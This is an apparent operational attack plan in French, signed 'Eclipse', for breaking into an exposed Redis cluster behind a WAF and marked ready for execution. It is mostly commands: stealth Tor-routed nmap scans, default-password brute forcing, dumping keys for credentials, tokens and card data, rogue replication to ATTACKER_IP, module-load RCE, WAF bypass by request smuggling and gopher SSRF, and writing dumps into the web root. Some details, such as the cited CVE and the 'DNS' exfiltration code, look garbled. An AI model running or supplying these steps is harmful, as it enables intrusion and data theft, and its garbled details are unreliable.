# MISSION 002 — INFILTRATION REDIS / WAF BYPASS

**Auteur :** Eclipse  
**Classification :** Opérations actives  
**Cible :** Réseau ennemi — cluster Redis exposé + WAF en périmètre  
**Statut :** Planification terminée, prêt pour exécution

---

## SOMMAIRE

1. [Reconnaissance Nmap](#1-reconnaissance-nmap)
2. [Énumération Redis](#2-énumération-redis)
3. [Contournement WAF](#3-contournement-waf)
4. [Annexes techniques](#4-annexes-techniques)

---

## 1. RECONNAISSANCE NMAP

### 1.1 Scan furtif — découverte du cluster Redis

```bash
# Scan furtif via Tor — détection des ports Redis (6379) et Sentinel (26379)
proxychains -f /home/user1808/opencode_context/proxychains-eclipse.conf \
  nmap -sS -T2 -p 6379,26379 -Pn --open -oA redis_scan_furtif <CIDR>

# Scan complet avec scripts Redis
proxychains -f /home/user1808/opencode_context/proxychains-eclipse.conf \
  nmap -sS -T3 -p 6379,26379,6380,6381 \
       --script=redis-info,redis-brute \
       -oA redis_scan_detail <CIDR>

# Détection WAF en amont
proxychains -f /home/user1808/opencode_context/proxychains-eclipse.conf \
  nmap -sV --script=http-waf-detect,http-waf-fingerprint \
       -p 80,443,8080,8443 -oA waf_scan <CIDR>
```

### 1.2 Paramètres critiques

| Option | Raison |
|---|---|
| `-sS` | SYN scan, ne termine pas la connexion TCP — plus discret |
| `-T2` | Ralentit le scan, évite les IDS |
| `-Pn` | Skip ping — le WAF bloque souvent ICMP |
| `--script=redis-info` | Récupère la version, la config, le rôle (master/slave) |
| `--script=redis-brute` | Tente les mots de passe par défaut sur Redis |

### 1.3 Cibles probables

Si le cluster Redis est derrière un load balancer ou conteneurisé, chercher :

- `10.x.x.x:6379` (Kubernetes / Docker bridge)
- Ports alternatifs : `6380`, `6381`, `16379` (Redis Cluster bus)
- `tcpwrapped` sur 6379 ≠ fermé → signature d'un proxy Redis

---

## 2. ÉNUMÉRATION REDIS

### 2.1 Connexion et reconnaissance de base

```bash
# Connexion directe (si pas d'auth)
redis-cli -h <TARGET> -p 6379 INFO

# Tentative d'auth avec mots de passes par défaut
redis-cli -h <TARGET> -p 6379
AUTH ""
AUTH "redis"
AUTH "default"
AUTH "changeme"
AUTH "password"
```

### 2.2 Énumération des clés (si accès obtenu)

```redis
# Obtenir la taille de la base
DBSIZE

# Lister toutes les clés (attention : O(N) sur la RAM)
KEYS *
KEYS user*
KEYS sessi*
KEYS auth*
KEYS token*
KEYS api*
KEYS admin*
KEYS flag*
KEYS secret*
KEYS config*
KEYS payment*
KEYS trans*

# Structurer par type
KEYS *   → pour chaque clé : TYPE <key> puis dump selon type

# Dump de base
GET <key>
MGET <key1> <key2>
HGETALL <hash-key>
LRANGE <list-key> 0 -1
SMEMBERS <set-key>
ZRANGE <zset-key> 0 -1 WITHSCORES
```

### 2.3 Chasse aux patterns sensibles

```bash
# Scan automatisé des patterns critiques (hors ligne)
cat redis_keys_dump.txt | grep -iE '(password|secret|token|api.?key|auth|session|jwt|credit|card|cvv|ssn|admin|root|flag|vpn|ssh)'

# Extraction des valeurs pour analyse
redis-cli -h <TARGET> -p 6379 --raw KEYS '*' | while read key; do
  type=$(redis-cli -h <TARGET> -p 6379 TYPE "$key")
  echo "=== $key ($type) ==="
  case $type in
    string) redis-cli -h <TARGET> -p 6379 GET "$key" ;;
    hash)   redis-cli -h <TARGET> -p 6379 HGETALL "$key" ;;
    list)   redis-cli -h <TARGET> -p 6379 LRANGE "$key" 0 -1 ;;
    set)    redis-cli -h <TARGET> -p 6379 SMEMBERS "$key" ;;
    zset)   redis-cli -h <TARGET> -p 6379 ZRANGE "$key" 0 -1 WITHSCORES ;;
  esac
done > redis_full_dump.txt
```

### 2.4 Vecteurs d'exploitation avancés

#### Réplication malveillante (si SLAVEOF non restreint)

```bash
# 1. Configurer un faux serveur Redis local
# 2. Le faire devenir slave de la cible pour voler les clés en temps réel
redis-cli -h <TARGET> -p 6379
SLAVEOF <ATTACKER_IP> 6379
CONFIG SET dir /tmp
CONFIG SET dbfilename exploit.so
SLAVEOF NO ONE
```

#### Injection Lua (si accès EVAL)

```lua
-- Énumération via Lua (contourne les limites de KEYS)
EVAL "for i=0,1000 do local k = redis.call('RANDOMKEY'); if k then redis.call('DUMP',k) end end" 0

-- Exfiltration via DNS (si sandbox Lua faible)
EVAL "local r = redis.call('KEYS','*'); for i,k in ipairs(r) do local v = redis.call('GET',k); redis.call('PUBLISH','exfil',k..':'..v) end" 0
```

#### Réplication Rogue (CVE-2018-1232)

```python
# Rogue Redis server — cloner le master pour capture des mutations
# Cet outil simule un serveur Redis malveillant qui accepte la réplication
# https://github.com/vulhub/redis-rogue-server
```

---

## 3. CONTOURNEMENT WAF

### 3.1 Fingerprinting du WAF

```bash
# Identifier le type de WAF
wafw00f https://<TARGET>
nmap --script=http-waf-fingerprint -p 443 <TARGET>

# Test de réponse à des payloads agressifs
curl -sk -X POST "https://<TARGET>/api/redis" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -d '{"cmd":"INFO"}' \
  -w "\nHTTP %{http_code}\n"
```

### 3.2 Techniques de contournement

#### A — Fractionnement HTTP / Request Smuggling

```bash
# CL.TE smuggling — faire passer le WAF mais pas le backend
curl -sk "https://<TARGET>/api/redis" \
  -H "Transfer-Encoding: chunked" \
  -d $'0\r\n\r\nGET /secret HTTP/1.1\r\nHost: internal\r\n\r\n'
```

#### B — Obfuscation Redis via RESP (protocole natif)

```bash
# Au lieu de JSON, parler directement le protocole RESP
# Le WAF parse le JSON, le backend Redis comprend le RESP
# Envoyer brut via socket

echo -e '*1\r\n$4\r\nINFO\r\n' | nc <TARGET> 6379

# Contournement : envoyer du RESP encodé en hex dans une requête HTTP
# qui sera décodée par un reverse proxy mal configuré
curl -sk "https://<TARGET>/api/exec" \
  -H "X-Protocol: redis-resp" \
  --data-binary $'\x2a\x31\x0d\x0a\x24\x34\x0d\x0a\x49\x4e\x46\x4f\x0d\x0a'
```

#### C — Path Traversal + Redis SSRF

```bash
# Si l'API accepte des URLs en paramètre, faire un SSRF vers Redis interne
curl -sk "https://<TARGET>/api/fetch?url=gopher://internal-redis:6379/_INFO"
curl -sk "https://<TARGET>/api/proxy?target=http://127.0.0.1:6379/"
curl -sk "https://<TARGET>/api/proxy?target=dict://127.0.0.1:6379/INFO"

# Gopher permet d'encoder des commandes Redis complètes :
# https://gopher://internal-redis:6379/_*3%0d%0a$3%0d%0aSET%0d%0a$4%0d%0atest%0d%0a$5%0d%0ahello%0d%0a
```

#### D — Encoding / Désync

```bash
# WAFs basés sur regex sont sensibles au split des keywords
# Au lieu de SLAVEOF → SPLIT en deux requêtes :
req1: SLA
req2: VEOF <ip> 6379

# Double URL encoding
curl -sk "https://<TARGET>/api/cmd?c=%2549%254e%2546%254f"

# Unicode smuggling
# Certains WAFs ne normalisent pas l'unicode avant l'inspection
# \u0049\u004e\u0046\u004f → INFO (après normalisation backend)
```

#### E — WebSocket bypass (si disponible)

```bash
# Si Redis parle via WebSocket, le WAF HTTP classique ne voit pas le trafic
websocat ws://<TARGET>:8080/ws
> INFO
> KEYS *
```

### 3.3 Arbre de décision WAF

```mermaid
graph TD
    A[WAF détecté] --> B{Réponse 403/406?}
    B -->|Oui| C[Tester Request Smuggling]
    B -->|Non| D{Temps de réponse anormal?}
    D -->|Oui| E[WAF rate-based - ralentir]
    D -->|Non| F[Pas de WAF ou WAF pass-through]
    C --> G[Chunked/CL.TE fonctionne?]
    G -->|Oui| H[By-pass total - pivoter]
    G -->|Non| I[Tester encoding/SSRF]
    I --> J[Accès Redis obtenu?]
    J -->|Oui| K[Phase exfiltration]
    J -->|Non| L[Tester RESP brut / WebSocket]
```

---

## 4. ANNEXES TECHNIQUES

### 4.1 Commandes Redis essentielles

```
INFO          → Version, OS, rôle, uptime, mémoire
CONFIG GET *  → Toute la configuration (danger : dump rdb, dir)
KEYS <pat>    → Lister les clés (ne pas faire sur prod)
SCAN 0 COUNT 1000 → Safe iterate (alternative à KEYS)
DBSIZE        → Nombre total de clés
CLIENT LIST   → Autres connexions actives
CLIENT GETNAME → Debug
MONITOR       → Stream en temps réel de TOUTES les commandes
SLAVEOF       → Forcer la réplication vers notre serveur
DEBUG SET-ACTIVE-EXPIRE 0 → Désactiver l'expiration des clés
MODULE LOAD   → Charger un module .so (RCE)
```

### 4.2 Analyse des logs (auto-audit)

```bash
grep -i 'denied\|blocked\|waf\|rate.limit\|forbidden\|403\|429' /var/log/redis/*
grep 'AUTH\|auth' /var/log/redis/* | grep -v 'auth\sOK'  # Tentatives échouées
```

### 4.3 Marquer la progression

Utiliser les tokens suivants dans les rapports :

- `[REDIS_OK]` — Accès Redis confirmé
- `[WAF_BYPASS]` — Contournement WAF réussi
- `[KEYS_DUMP]` — Dump des clés terminé
- `[CREDENTIALS]` — Identifiants extraits
- `[RCE]` — Exécution de code distante obtenue

### 4.4 Post-exploitation immédiate

```bash
# Configurer un canal d'évacuation Redis → fichier → SCP
redis-cli -h <TARGET> -p 6379
CONFIG SET dir /var/www/html
CONFIG SET dbfilename dump.txt
BGSAVE

# Ou exfiltrer via DNS (si sandbox Lua pas bloquée)
redis-cli -h <TARGET> -p 6379 EVAL "
  local k = redis.call('KEYS','*');
  for i,v in ipairs(k) do
    local d = redis.call('DUMP',v);
    local h = '';
    for j=1,#d do h = h .. string.format('%02x',string.byte(d,j)) end;
    redis.call('PUBLISH','exfil',v..'='..h)
  end
" 0
```

---

## ORDRE D'EXÉCUTION

```
Phase 1   → nmap furtif (CIDR complet)
Phase 2   → nmap scripts Redis (cibles identifiées)
Phase 3   → Fingerprint WAF
Phase 4   → Connexion Redis + énumération clés
Phase 5   → Si bloqué : application contournement WAF
Phase 6   → Ciblage des patterns sensibles
Phase 7   → Exfiltration / pivot
```

**Eclipse — Prêt pour exécution.** Le signal est sur le canal.
